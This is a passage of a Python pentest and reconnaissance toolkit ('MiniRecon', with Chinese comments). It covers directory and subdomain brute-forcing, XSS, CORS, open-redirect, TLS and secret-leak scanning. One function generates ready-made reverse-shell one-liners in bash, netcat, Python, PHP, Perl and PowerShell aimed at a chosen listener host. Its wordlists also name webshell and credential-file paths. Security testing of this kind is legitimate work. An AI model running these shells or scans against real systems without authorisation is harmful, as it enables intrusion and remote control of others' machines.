    "app", "application", "web", "webapp", "site", "www", "blog", "news", "shop", "store",
    "forum", "bbs", "chat", "im", "video", "music", "photo", "gallery", "album",
    # 补充：常见 CMS / 面板 / 接口
    "phpmyadmin", "pma", "myadmin", "adminer.php", "adminer", "mysqladmin",
    "manager/html", "host-manager/html", "jmx-console", "web-console", "console/login",
    "ueditor", "kindeditor", "fckeditor", "ckeditor", "editor", "uploadify",
    "wp-content", "wp-includes", "wp-json/wp/v2/users", "wp-cron.php", "xmlrpc.php",
    "joomla", "administrator/index.php", "drupal", "typo3", "magento", "shopify",
    "thinkphp", "index.php?s=", "trace.axd", "elmah.axd", "appsettings.json",
    "web.config.bak", "global.asax", "bin/", "obj/", "App_Data/", "App_Code/",
    "api/swagger", "api/docs", "api/graphql", "api/internal", "api/debug",
    "internal/api", "internal/", "private/", "secret", "secrets", "keys", "key.pem",
    "id_rsa", "id_dsa", ".ssh/", "credentials", "credentials.json", "token", "tokens",
    "auth/login", "oauth/token", "saml/metadata", "cas/login", "sso/login",
    "ping", "version", "info", "about", "env", "environment", "properties",
    "manifest.json", "asset-manifest.json", "service-worker.js", "swagger.yaml",
    "openapi.yaml", "graphql/schema", "rest/api", "soap?wsdl", "wsdl", "?wsdl",
    "cgi-bin/", "cgi-bin/test.cgi", "shell.php", "cmd.php", "eval.php", "up.php",
    "webshell.php", "1.php", "test.jsp", "test.aspx", "test.action", "struts/",
]

# 内置词表放在 data/ 下，由 tools/gen-wordlists.py 生成；缺文件时回落到代码里的旧清单。
def load_embedded_wordlist(name: str) -> list:
    """读 data/<name>（一行一个，# 注释与空行忽略）；读不到返回空列表。"""
    path = _DATA_DIR / name
    try:
        text = path.read_text(encoding="utf-8")
    except OSError:
        return []
    return [line.strip() for line in text.splitlines()
            if line.strip() and not line.lstrip().startswith("#")]


DIR_WORDLIST = load_embedded_wordlist("dir.txt") or _DIR_WORDLIST_INLINE


def _header(response: HttpResult, name: str) -> str:
    for key, value in response.headers.items():
        if key.lower() == name.lower():
            return value
    return ""


def dns_lookup(host: str) -> list:
    findings = []
    try:
        infos = socket.getaddrinfo(host, None)
    except socket.gaierror as exc:
        return [{"type": "dns-error", "severity": "low", "title": "解析失败", "detail": str(exc)}]
    v4 = sorted({info[4][0] for info in infos if info[0] == socket.AF_INET})
    v6 = sorted({info[4][0] for info in infos if info[0] == socket.AF_INET6})
    for ip in v4:
        findings.append({"type": "dns-a", "severity": "info", "title": "A 记录", "detail": ip})
    for ip in v6:
        findings.append({"type": "dns-aaaa", "severity": "info", "title": "AAAA 记录", "detail": ip})
    for ip in (v4 + v6)[:4]:
        try:
            name, _aliases, _addrs = socket.gethostbyaddr(ip)
            findings.append({"type": "dns-ptr", "severity": "info", "title": "反向解析",
                             "detail": f"{ip} → {name}"})
        except OSError:
            pass
    if not findings:
        findings.append({"type": "dns-empty", "severity": "low", "title": "没有解析结果",
                         "detail": "域名存在但没有 A/AAAA 记录"})
    return findings


def load_wordlist(path: str | None) -> list | None:
    """从文件读词表（一行一个，# 开头和空行忽略）。"""
    if not path:
        return None
    file = Path(path).expanduser()
    if not file.is_file():
        raise SystemExit(f"词表文件不存在：{file}")
    words = []
    for line in file.read_text(encoding="utf-8", errors="replace").splitlines():
        word = line.strip()
        if word and not word.startswith("#"):
            words.append(word)
    if not words:
        raise SystemExit(f"词表是空的：{file}")
    return words


BATCH_MODULES = {
    "scan": "target", "head": "url", "dirb": "url", "leak": "url",
    "tlsconf": "host", "expose": "host", "xss": "url", "cors": "url",
}


def load_targets(path: str) -> list:
    """读批量目标文件：一行一个，忽略空行和 # 注释。"""
    file = Path(path).expanduser()
    if not file.is_file():
        raise SystemExit(f"目标文件不存在：{file}")
    targets = []
    for line in file.read_text(encoding="utf-8", errors="replace").splitlines():
        line = line.split("#", 1)[0].strip()
        if line:
            targets.append(line)
    if not targets:
        raise SystemExit(f"目标文件是空的：{file}")
    return targets


def run_batch(args, attr: str, func, kind: str) -> None:
    """对目标文件里的每个目标跑同一条命令，最后合成一份汇总报告。"""
    targets = load_targets(args.targets)
    _out(f"批量{kind}：{len(targets)} 个目标（词表/并发按各模块默认）")
    rows, all_findings, failed = [], [], []
    for index, target in enumerate(targets, 1):
        sub = argparse.Namespace(**vars(args))
        setattr(sub, attr, target)
        sub.targets = None
        setattr(sub, "json", False)
        before = len(_REPORT_LOG)
        buffer = io.StringIO()
        try:
            with contextlib.redirect_stdout(buffer), contextlib.redirect_stderr(buffer):
                func(sub)
        except SystemExit as exc:
            failed.append((target, str(exc)))
            _out(f"  [{index}/{len(targets)}] {target:<34} 跳过：{exc}")
            continue
        except Exception as exc:  # 单个目标失败不该中断整批
            failed.append((target, f"{type(exc).__name__}: {exc}"))
            _out(f"  [{index}/{len(targets)}] {target:<34} 失败：{type(exc).__name__}")
            continue
        findings = []
        for path in _REPORT_LOG[before:]:
            try:
                payload = json.loads(Path(path).read_text(encoding="utf-8"))
            except (OSError, ValueError):
                continue
            if payload.get("kind", "").endswith("-batch"):
                continue
            for finding in payload.get("findings") or []:
                item = dict(finding)
                item["target"] = target
                findings.append(item)
        all_findings.extend(findings)
        counts = {sev: sum(1 for f in findings if f.get("severity") == sev)
                  for sev in ("high", "medium", "low")}
        rows.append((target, len(findings), counts))
        _out(f"  [{index}/{len(targets)}] {target:<34} {len(findings):>2} 条"
             + ("  高危 %d" % counts["high"] if counts["high"] else ""))

    if args.json:
        print(json.dumps({"targets": targets, "findings": all_findings,
                          "failed": [{"target": t, "error": e} for t, e in failed]},
                         ensure_ascii=False, indent=2))
    else:
        _out("")
        _out(f"{'目标':<36}{'发现':>6}{'高危':>6}{'中危':>6}")
        for target, count, counts in rows:
            _out(f"{target:<36}{count:>6}{counts['high']:>6}{counts['medium']:>6}")
        if failed:
            warn(f"{len(failed)} 个目标失败：" + "、".join(t for t, _ in failed[:5]))
    saved = save_report(f"{kind}-batch", f"{len(targets)} 个目标", all_findings,
                        meta={"targets": targets, "failed": [t for t, _ in failed]})
    if not args.json:
        ok(f"汇总报告：{saved}")
    _out("")


def dir_bruteforce(base_url: str, timeout: float = 6.0, threads: int = 16,
                   words: list | None = None) -> list:
    base = base_url.rstrip("/") + "/"
    words = words or DIR_WORDLIST
    probe = http_request(base, timeout=timeout, allow_redirects=False)
    if not probe.ok:
        raise SystemExit(f"无法访问目标：{base}（{probe.error}）")
    # 软 404 基线：随机路径多采两次，长度容差按页面大小缩放（静态站固定长度噪声大）
    baselines = []
    for _ in range(2):
        r = http_request(base + "mk-notfound-" + uuid.uuid4().hex[:8],
                         timeout=timeout, allow_redirects=False)
        baselines.append((r.status or 0, len(r.body)))

    def looks_like_soft_404(status: int, length: int) -> bool:
        for b_status, b_len in baselines:
            if status != b_status:
                continue
            if abs(length - b_len) <= max(40, int(b_len * 0.02)):
                return True
        return False

    sensitive = (".git", ".env", "backup", "config", "db", "dump", "admin", "console",
                 "debug", "actuator", "swagger", ".svn", "web.config", "phpinfo")

    def check(word: str):
        response = http_request(base + word, timeout=timeout, allow_redirects=False)
        status = response.status or 0
        if status not in (200, 204, 206, 301, 302, 303, 307, 308, 401, 403, 405, 500):
            return None
        if looks_like_soft_404(status, len(response.body)):
            return None  # 软 404：和随机路径一个样
        return {
            "type": "dir-found",
            "severity": "medium" if any(key in word.lower() for key in sensitive) else "info",
            "title": f"/{word.lstrip('/')}",
            "detail": f"HTTP {status} · {len(response.body)}B"
                      + (f" → {_header(response, 'Location')}" if _header(response, "Location") else ""),
            "url": base + word,
            "status": status,
        }

    findings = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=max(4, min(threads, 32))) as pool:
        for result in pool.map(check, words):
            if result:
                findings.append(result)
    findings.sort(key=lambda item: item["url"])
    return findings


def ssl_cert_info(host: str, port: int = 443, timeout: float = 15.0) -> list:
    if not shutil.which("openssl"):
        return [{"type": "ssl-error", "severity": "low", "title": "缺少 openssl", "detail": "系统里没有 openssl 命令"}]
    try:
        first = subprocess.run(
            ["openssl", "s_client", "-connect", f"{host}:{port}", "-servername", host, "-showcerts"],
            input=b"", capture_output=True, timeout=timeout,
        )
        second = subprocess.run(
            ["openssl", "x509", "-noout", "-subject", "-issuer", "-dates", "-fingerprint", "-sha256"],
            input=first.stdout, capture_output=True, timeout=timeout,
        )
    except subprocess.TimeoutExpired:
        return [{"type": "ssl-error", "severity": "low", "title": "连接超时",
                 "detail": f"{host}:{port} 在 {timeout:.0f}s 内没有完成 TLS 握手"}]
    text = second.stdout.decode("utf-8", "replace").strip()
    if not text:
        error = first.stderr.decode("utf-8", "replace").strip().splitlines()
        return [{"type": "ssl-error", "severity": "low", "title": "无法读取证书",
                 "detail": (error[-1] if error else "TLS 握手失败")[:200]}]
    findings = []
    for line in text.splitlines():
        if "=" not in line:
            continue
        key, value = line.split("=", 1)
        key = key.strip()
        value = value.strip()
        title = {
            "subject": "证书主体",
            "issuer": "签发者",
            "notBefore": "生效时间",
            "notAfter": "到期时间",
            "SHA256 Fingerprint": "SHA256 指纹",
        }.get(key, key)
        findings.append({"type": "ssl-cert", "severity": "info", "title": title, "detail": value})
        if key == "notAfter":
            try:
                expired_at = datetime.strptime(" ".join(value.split()[:-1]), "%b %d %H:%M:%S %Y")
                days = (expired_at - datetime.now()).days
                if days < 0:
                    findings.append({"type": "ssl-expired", "severity": "high", "title": "证书已过期",
                                     "detail": f"已过期 {-days} 天"})
                elif days < 30:
                    findings.append({"type": "ssl-expiring", "severity": "medium", "title": "证书即将过期",
                                     "detail": f"还有 {days} 天"})
            except ValueError:
                pass
    return findings


def collect_points(url: str, timeout: float = 8.0) -> list:
    """收集 URL 查询参数 + 页面表单字段，作为注入点。"""
    points = []
    parts = urllib.parse.urlsplit(url)
    query = urllib.parse.parse_qs(parts.query, keep_blank_values=True)
    for name, values in query.items():
        points.append({"location": "GET", "endpoint": url, "param": name, "value": values[0]})

    page = http_request(url, timeout=timeout)
    if not page.ok:
        return points
    fillable = ("text", "password", "search", "email", "url", "number", "tel", "textarea", "")
    for form in discover_forms(page.body, url):
        inputs = [item for item in form["inputs"] if item["name"]]
        base = {
            item["name"]: (item["value"] or ("1" if item["type"] == "number" else ""))
            for item in inputs
        }
        for item in inputs:
            if item["type"] not in fillable:
                continue
            points.append({
                "location": form["method"].upper(),
                "endpoint": form["action_url"],
                "param": item["name"],
                "value": base[item["name"]] or "test",
                "form": form,
                "base": base,
            })
    return points


def send_point(point: dict, value: str, timeout: float) -> HttpResult:
    if "form" in point:
        data = dict(point["base"])
        data[point["param"]] = value
        return submit_form(point["form"], data, timeout)
    return http_request(with_param(point["endpoint"], point["param"], value), timeout=timeout)


def _reflect_context(body: str, needle: str) -> tuple[str, str]:
    """判断反射落在哪种上下文里：text / attr / script / comment。

    返回 (context, 说明)。只做字符串定位，不追求完整 HTML 解析。
    """
    index = body.find(needle)
    if index < 0:
        return "none", "没有原样出现"
    before = body[:index]
    # 注释里
    if before.count("<!--") > before.count("-->"):
        return "comment", "落在 HTML 注释里"
    # 脚本 / 样式块里
    for tag in ("script", "style"):
        opened = before.rfind(f"<{tag}")
        closed = before.rfind(f"</{tag}>")
        if opened > closed:
            return "script", f"落在 <{tag}> 块里"
    # 属性值里：往前找最近的 '<' 与 '>'，两者之间还有 '=' 且引号未闭合
    lt, gt = before.rfind("<"), before.rfind(">")
    if lt > gt:
        fragment = before[lt:]
        if "=" in fragment and fragment.count('"') % 2 == 1:
            return "attr", "落在双引号属性值里"
        if "=" in fragment and fragment.count("'") % 2 == 1:
            return "attr", "落在单引号属性值里"
    return "text", "落在 HTML 文本节点里"


def xss_scan(url: str, timeout: float = 8.0) -> list:
    marker = "mkx" + uuid.uuid4().hex[:8]
    payload = f"<b>{marker}</b>"
    probe = http_request(url, timeout=timeout)
    if not probe.ok:
        raise SystemExit(f"无法访问目标：{url}（{probe.error}）")
    findings = []
    for point in collect_points(url, timeout):
        response = send_point(point, payload, timeout)
        if not response.ok:
            continue
        body = response.body
        if payload in body:
            context, where = _reflect_context(body, payload)
            severity = {"text": "high", "attr": "medium", "script": "medium"}.get(context, "low")
            findings.append({
                "type": "xss-reflect", "severity": severity,
                "title": "疑似反射型 XSS" if context == "text" else "参数反射（上下文受限）",
                "detail": f"{point['location']} 参数 {point['param']}：标记原样反射，{where}",
                "param": point["param"], "payload": payload, "context": context,
                "evidence": f"注入的 <b> 标签未经转义出现，{where}"
                            + ("；文本节点可执行" if context == "text"
                               else "；要利用还需闭合当前上下文"),
            })
        elif marker in body:
            findings.append({
                "type": "xss-encoded", "severity": "low", "title": "参数被反射（已转义）",
                "detail": f"{point['location']} 参数 {point['param']}：内容反射但 HTML 已编码",
                "param": point["param"], "payload": payload,
                "evidence": "标记出现，但 < > 被转义，暂不可利用",
            })
    return findings


def cors_check(url: str, timeout: float = 8.0,
               origin: str = "https://mk-cors-test.example") -> list:
    response = http_request(url, timeout=timeout, extra_headers={"Origin": origin})
    if not response.ok:
        raise SystemExit(f"无法访问目标：{url}（{response.error}）")
    allow_origin = _header(response, "Access-Control-Allow-Origin")
    allow_credentials = _header(response, "Access-Control-Allow-Credentials")
    findings = []
    if allow_origin == origin and allow_credentials.lower() == "true":
        findings.append({
            "type": "cors-wildcard-credential", "severity": "high", "title": "CORS 反射 Origin + 允许凭证",
            "detail": f"Access-Control-Allow-Origin 反射为 {origin}，且 Allow-Credentials: true",
        })
    elif allow_origin == origin:
        findings.append({
            "type": "cors-reflect", "severity": "medium", "title": "CORS 反射任意 Origin",
            "detail": f"Access-Control-Allow-Origin 直接反射请求头：{origin}",
        })
    elif allow_origin == "*" and allow_credentials.lower() == "true":
        findings.append({
            "type": "cors-star-credential", "severity": "medium", "title": "CORS 通配符 + 允许凭证",
            "detail": "Allow-Origin: * 且 Allow-Credentials: true（浏览器会拒绝，但配置有风险）",
        })
    elif allow_origin == "*":
        findings.append({
            "type": "cors-star", "severity": "low", "title": "CORS 允许任意来源",
            "detail": "Allow-Origin: *；若接口返回敏感数据，任何站点都能读取",
        })
    else:
        findings.append({
            "type": "cors-none", "severity": "info", "title": "没有宽松的 CORS 配置",
            "detail": f"Access-Control-Allow-Origin = {allow_origin or '未返回'}",
        })
    return findings


def codec_transform(text: str, op: str) -> list:
    op = op.lower()
    try:
        if op == "md5":
            result = hashlib.md5(text.encode()).hexdigest()
        elif op == "sha1":
            result = hashlib.sha1(text.encode()).hexdigest()
        elif op == "sha256":
            result = hashlib.sha256(text.encode()).hexdigest()
        elif op == "sha512":
            result = hashlib.sha512(text.encode()).hexdigest()
        elif op in ("base64", "base64-encode"):
            result = base64.b64encode(text.encode()).decode()
        elif op in ("base64-decode", "unbase64"):
            raw = base64.b64decode(text + "=" * (-len(text) % 4))
            result = raw.decode("utf-8")
        elif op in ("url", "url-encode"):
            result = urllib.parse.quote(text, safe="")
        elif op == "url-decode":
            result = urllib.parse.unquote(text)
        elif op == "hex":
            result = text.encode().hex()
        elif op == "hex-decode":
            result = bytes.fromhex(text).decode("utf-8")
        elif op == "rot13":
            table = str.maketrans(
                "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
                "NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm",
            )
            result = text.translate(table)
        else:
            raise ValueError(f"不支持的操作：{op}")
    except Exception as exc:
        return [{"type": "codec-error", "severity": "low", "title": "处理失败", "detail": str(exc)}]
    return [{"type": "codec-result", "severity": "info", "title": op.upper(), "detail": result}]


def _b64url_decode(segment: str) -> bytes:
    return base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4))


def jwt_decode(token: str) -> list:
    parts = token.strip().split(".")
    if len(parts) != 3:
        return [{"type": "jwt-error", "severity": "low", "title": "不是 JWT",
                 "detail": "JWT 应该是三段 base64url，用 . 分隔"}]
    findings = []
    for index, name in ((0, "Header"), (1, "Payload")):
        try:
            data = json.loads(_b64url_decode(parts[index]))
            findings.append({
                "type": "jwt-part", "severity": "info", "title": name,
                "detail": json.dumps(data, ensure_ascii=False, indent=2),
            })
        except Exception as exc:
            findings.append({"type": "jwt-error", "severity": "low", "title": f"{name} 解析失败",
                             "detail": str(exc)})
    findings.append({
        "type": "jwt-note", "severity": "info", "title": "签名段（未校验）",
        "detail": f"{parts[2][:40]}{'…' if len(parts[2]) > 40 else ''}\n"
                  "MiniRecon 只做解码，不验证签名、也不尝试破解。",
    })
    return findings


def reverse_shells(lhost: str, lport: int) -> list:
    listener = f"nc -lvnp {lport}"
    templates = [
        ("Bash", "需要目标 bash 支持 /dev/tcp", f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"),
        ("Netcat (mkfifo)", "兼容性最好，目标要有 nc",
         f"rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc {lhost} {lport} > /tmp/f"),
        ("Python 3", "目标有 python3 即可",
         f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{lhost}\",{lport}));"
         f"[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'"),
        ("PHP", "命令行 PHP",
         f"php -r '$sock=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"),
        ("Perl", "目标有 perl",
         f"perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,"
         "getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){"
         "open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}'"),
    ]
    powershell = (
        "powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('LHOST',LPORT);"
        "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
        "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
        "$r=(iex $d 2>&1 | Out-String);$s.Write(([text.encoding]::ASCII).GetBytes($r),0,$r.Length);"
        "\"`nPS> \"}\""
    ).replace("LHOST", lhost).replace("LPORT", str(lport))
    templates.append(("PowerShell", "Windows 目标", powershell))
    return [
        {"type": "payload", "severity": "info", "title": name, "detail": command,
         "note": note + f"；监听：{listener}"}
        for name, note, command in templates
    ]


def net_diag(action: str, host: str) -> tuple[list, str]:
    system = platform.system()
    commands = {
        "ping": ["ping", "-c", "4"] + (["-W", "2000"] if system == "Darwin" else ["-W", "2"]) + [host],
        "traceroute": ["traceroute", "-m", "12", "-w", "2", host],
        "whois": ["whois", host],
    }
    command = commands.get(action)
    if not command:
        return [{"type": "net-error", "severity": "low", "title": "未知操作", "detail": action}], ""
    executable = shutil.which(command[0])
    if not executable:
        return [{"type": "net-error", "severity": "low", "title": f"缺少 {command[0]}",
                 "detail": "系统里没有这个命令"}], ""
    try:
        proc = subprocess.run(command, capture_output=True, text=True, timeout=40)
        output = (proc.stdout or proc.stderr or "").strip()
    except subprocess.TimeoutExpired:
        return [{"type": "net-error", "severity": "low", "title": "超时",
                 "detail": f"{action} 超过 40 秒"}], ""
    if action == "ping":
        summary = [line for line in output.splitlines()
                   if "packet loss" in line or "received" in line or "min/avg" in line]
        findings = [{"type": "net-ping", "severity": "info", "title": "Ping 结果",
                     "detail": line.strip()} for line in summary]
    else:
        findings = [{"type": f"net-{action}", "severity": "info",
                     "title": f"{action} 完成", "detail": f"{len(output.splitlines())} 行输出"}]
    return findings, output



# ---------------------------------------------------------------- 深度侦察

_SUBDOMAIN_WORDS_INLINE = [
    # 基础 / 主站
    "www", "m", "mobile", "wap", "web", "app", "apps", "api", "api2", "apis", "rest",
    "static", "cdn", "img", "images", "assets", "media", "video", "download", "dl",
    # 环境
    "dev", "develop", "development", "test", "testing", "qa", "uat", "stage", "staging",
    "pre", "preprod", "prod", "production", "demo", "sandbox", "beta", "alpha", "canary",
    "old", "new", "v1", "v2", "legacy",
    # 运维 / 基础设施
    "jenkins", "ci", "cd", "build", "gitlab", "git", "gitea", "gogs", "bitbucket",
    "svn", "jira", "confluence", "wiki", "docs", "documentation", "help", "support",
    "status", "health", "monitor", "monitoring", "metrics", "grafana", "kibana",
    "prometheus", "nagios", "zabbix", "sentry", "jaeger", "zipkin", "logs", "elk",
    "kibana4", "elastic", "elasticsearch", "solr", "zookeeper", "consul", "nacos",
    "eureka", "rabbitmq", "kafka", "redis", "mysql", "mongo", "mongodb", "postgres",
    "db", "database", "sql", "backup", "bak", "ftp", "sftp", "ssh", "vpn", "proxy",
    "gateway", "gw", "ns1", "ns2", "dns", "mail", "email", "smtp", "pop", "imap",
    "webmail", "mx", "ns", "dns1", "dns2",
    # 认证 / 权限
    "auth", "sso", "login", "signin", "oauth", "idp", "ldap", "ad", "account", "accounts",
    "user", "users", "member", "members", "profile", "passport", "secure",
    # 管理后台
    "admin", "administrator", "manage", "management", "console", "dashboard", "panel",
    "cpanel", "portal", "intranet", "internal", "office", "oa", "erp", "crm", "hr",
    "finance", "pay", "payment", "order", "orders", "shop", "store", "mall",
    # 业务 / 内容
    "blog", "news", "press", "forum", "bbs", "chat", "im", "meet", "meeting", "zoom",
    "video", "live", "stream", "music", "photo", "gallery", "album", "upload", "uploads",
    "downloads", "files", "file", "share", "drive", "cloud", "pan", "oss", "s3", "bucket",
    # 容器 / 编排 / 制品
    "k8s", "kubernetes", "rancher", "portainer", "docker", "registry", "harbor",
    "nexus", "artifactory", "repo", "repository", "npm", "pypi", "maven",
    # 其它常见前缀
    "test1", "test2", "dev1", "dev2", "app1", "app2", "api1", "api2", "web1", "web2",
    "www2", "www3", "m1", "m2", "mobile2", "stat", "stats", "analytics", "track",
    "tracking", "log", "report", "reports", "data", "bigdata", "bi", "warehouse",
    "search", "es", "cache", "session", "sessions", "queue", "task", "tasks", "job",
    "jobs", "cron", "schedule", "worker", "ws", "wss", "socket", "push", "notify",
    "sms", "voice", "call", "ivr", "wechat", "wx", "alipay", "unionpay", "pay2",
    # 补充：云 / 数据 / 边缘
    "aliyun", "aws", "azure", "gcp", "tencent", "qcloud", "oss-cn", "s3-cn",
    "edge", "origin", "img1", "img2", "static1", "static2", "cdn1", "cdn2",
    "assets1", "assets2", "media1", "media2", "video1", "video2",
    "monitor2", "grafana2", "kibana2", "log1", "log2", "trace", "apm",
    "sentinel", "istio", "envoy", "kong", "apisix", "traefik", "haproxy", "nginx",
    "lb", "slb", "elb", "vip", "bastion", "jump", "jumpserver", "teleport",
    "kube", "k8s2", "helm", "argocd", "flux", "tekton", "spinnaker",
    "sonar", "sonarqube", "checkmarx", "fortify", "vuln", "sca", "blackduck",
    "gitea2", "gitlab2", "jenkins2", "build2", "ci2", "cd2", "deploy", "release",
    "beta2", "demo2", "test3", "dev3", "uat2", "stage2", "pre2", "prod2",
    "vpn2", "ssl", "cert", "ca", "pki", "ocsp", "crl",
    "mail2", "smtp2", "mx1", "mx2", "imap2", "pop3", "exchange", "owa",
]

SUBDOMAIN_WORDS = load_embedded_wordlist("subdomains.txt") or _SUBDOMAIN_WORDS_INLINE

SENSITIVE_SUBDOMAINS = {
    "admin", "vpn", "sso", "jenkins", "gitlab", "db", "mysql", "redis",
    "internal", "intranet", "git", "ci", "monitor",
}


def _clean_host(raw: str) -> str:
    host = (raw or "").strip().lower()
    if "://" in host:
        host = urllib.parse.urlsplit(host).hostname or host
    host = host.strip("[]")
    if host.count(":") == 1:
        host = host.split(":", 1)[0]
    return host.rstrip(".")


def subdomain_enum(domain: str, timeout: float = 2.0, threads: int = 16,
                   words: list | None = None) -> list:
    domain = _clean_host(domain)
    if not domain or "." not in domain:
        raise SystemExit(f"子域名枚举需要一个域名，而不是 {domain or '空值'}")
    words = words or SUBDOMAIN_WORDS
    wildcard_ip = _resolve(f"mk-wild-{uuid.uuid4().hex[:8]}.{domain}")

    def check(word: str):
        host = f"{word}.{domain}"
        ip = _resolve(host)
        if not ip:
            return None
        if wildcard_ip and ip == wildcard_ip:
            return None  # 泛解析：所有子域都指向同一个地址，结果不可信
        return {
            "type": "subdomain",
            "severity": "low" if word in SENSITIVE_SUBDOMAINS else "info",
            "title": host,
            "detail": ip,
            "host": host,
            "address": ip,
        }

    findings = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=max(4, min(threads, 32))) as pool:
        for result in pool.map(check, words):
            if result:
                findings.append(result)
    findings.sort(key=lambda item: item["title"])
    if not findings:
        findings.append({
            "type": "subdomain-none", "severity": "info", "title": "没有解析出子域名",
            "detail": f"{domain} 下没有命中内置字典" + ("（检测到泛解析，结果已排除）" if wildcard_ip else ""),
        })
    return findings


LEAK_PATTERNS = [
    ("aws-key", re.compile(r"\bAKIA[0-9A-Z]{16}\b"), "high", "AWS Access Key"),
    ("google-key", re.compile(r"\bAIza[0-9A-Za-z_\-]{35}\b"), "medium", "Google API Key"),
    ("github-token", re.compile(r"\bgh[pousr]_[A-Za-z0-9]{36,}\b"), "high", "GitHub Token"),
    ("slack-token", re.compile(r"\bxox[baprs]-[A-Za-z0-9\-]{10,}\b"), "high", "Slack Token"),
    ("private-key", re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----"), "high", "私钥"),
    ("jwt", re.compile(r"\beyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\b"),
     "low", "JWT"),
    ("email", re.compile(r"\b[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}\b"), "info", "邮箱地址"),
    ("private-ip", re.compile(r"\b(?:10\.\d{1,3}|192\.168|172\.(?:1[6-9]|2\d|3[01]))\.\d{1,3}\.\d{1,3}\b"),
     "low", "内网地址"),
]


LEAK_PLACEHOLDERS = ("EXAMPLE", "XXXX", "YOUR_", "YOUR-", "CHANGEME", "PLACEHOLDER",
                     "AKIAIOSFODNN7EXAMPLE", "0123456789", "demo", "dummy")


def _looks_placeholder(value: str) -> bool:
    upper = value.upper()
    return any(hint.upper() in upper for hint in LEAK_PLACEHOLDERS)


def leak_scan(url: str, timeout: float = 8.0) -> list:
    response = http_request(url, timeout=timeout)
    if not response.ok:
        raise SystemExit(f"无法访问目标：{url}（{response.error}）")
    body = response.body
    findings, seen = [], set()
    for kind, pattern, severity, title in LEAK_PATTERNS:
        for value in pattern.findall(body)[:10]:
            if kind == "email" and value.lower().endswith((".png", ".jpg", ".jpeg", ".gif", ".css", ".js")):
                continue
            if kind != "email" and _looks_placeholder(value):
                continue  # 文档示例里的假 key，别当泄露报
            key = (kind, value)
            if key in seen:
                continue
            seen.add(key)
            findings.append({"type": f"leak-{kind}", "severity": severity,
                             "title": title, "detail": value[:120], "evidence": value[:120]})
    for comment in re.findall(r"<!--(.*?)-->", body, re.S)[:20]:
        lowered = comment.lower()
        snippet = " ".join(comment.split())[:120]
        if any(word in lowered for word in ("password", "passwd", "secret", "token", "api_key", "apikey")):
            findings.append({"type": "leak-comment", "severity": "medium",
                             "title": "注释里疑似口令 / 密钥", "detail": snippet})
        elif any(word in lowered for word in ("todo", "fixme", "hack")):
            findings.append({"type": "leak-todo", "severity": "info",
                             "title": "开发备注", "detail": snippet})
    if not findings:
        findings.append({"type": "leak-none", "severity": "info", "title": "没有发现明显泄露",
                         "detail": "页面里没有命中内置特征"})
    return findings[:40]


REDIRECT_PARAMS = [
    "redirect", "url", "next", "return", "returnUrl", "continue", "target", "dest",
    "destination", "callback", "goto", "out", "link", "r", "u", "to", "forward",
]


def open_redirect_scan(url: str, timeout: float = 8.0) -> list:
    marker = "https://mk-redirect.example/"
    existing = [name for name, _value in urllib.parse.parse_qsl(urllib.parse.urlsplit(url).query)]
    names = list(dict.fromkeys(existing + REDIRECT_PARAMS))[:24]
    findings, reachable = [], False
    for name in names:
        probe = with_param(url, name, marker)
        response = http_request(probe, timeout=timeout, allow_redirects=False)
        if response.status is None:
            continue
        reachable = True
        location = _header(response, "Location")
        if location and "mk-redirect.example" in location:
            findings.append({"type": "open-redirect", "severity": "high",
                             "title": f"开放重定向：{name}", "detail": location,
                             "param": name, "url": probe})
    if not reachable:
        raise SystemExit(f"无法访问目标：{url}")
    if not findings:
        findings.append({"type": "redirect-none", "severity": "info",
                         "title": "没有发现开放重定向",
                         "detail": f"试了 {len(names)} 个常见跳转参数"})
    return findings


TLS_CHECKS = [("-tls1", "TLS 1.0"), ("-tls1_1", "TLS 1.1"),
              ("-tls1_2", "TLS 1.2"), ("-tls1_3", "TLS 1.3")]


def _openssl_probe(host: str, port: int, extra: list, timeout: float) -> tuple:
    """返回 (状态, 输出)。状态：ok / rejected / local-unsupported / timeout。

    openssl 4 在本机就禁用 TLS 1.0/1.1 和老套件，此时输出 `no protocols available`，
    不能当成「服务端不支持」，否则会把本机限制错误归因给目标。
    """
    try:
        proc = subprocess.run(
            ["openssl", "s_client", "-connect", f"{host}:{port}", "-servername", host]
            + extra + ["-brief"],
            input=b"", capture_output=True, timeout=timeout,
        )
    except subprocess.TimeoutExpired:
        return "timeout", "timeout"
    output = (proc.stdout + proc.stderr).decode("utf-8", "replace")
    low = output.lower()
    if "no protocols available" in low or "no ciphers available" in low or "unknown option" in low:
        return "local-unsupported", output
    if "CONNECTION ESTABLISHED" in output or "Protocol version" in output:
        return "ok", output
    return "rejected", output


def tls_config(host: str, port: int = 443, timeout: float = 15.0) -> list:
    host = _clean_host(host)
    if not shutil.which("openssl"):
        return [{"type": "tls-error", "severity": "low", "title": "缺少 openssl",
                 "detail": "系统里没有 openssl 命令"}]
    findings, skipped = [], []
    for flag, label in TLS_CHECKS:
        state, _output = _openssl_probe(host, port, [flag], timeout)
        # 握手偶尔会被对端限流/抖动打回；TLS 1.2 / 1.3 判定前先复测一次，避免误报「不支持」
        if state == "rejected" and label in ("TLS 1.2", "TLS 1.3"):
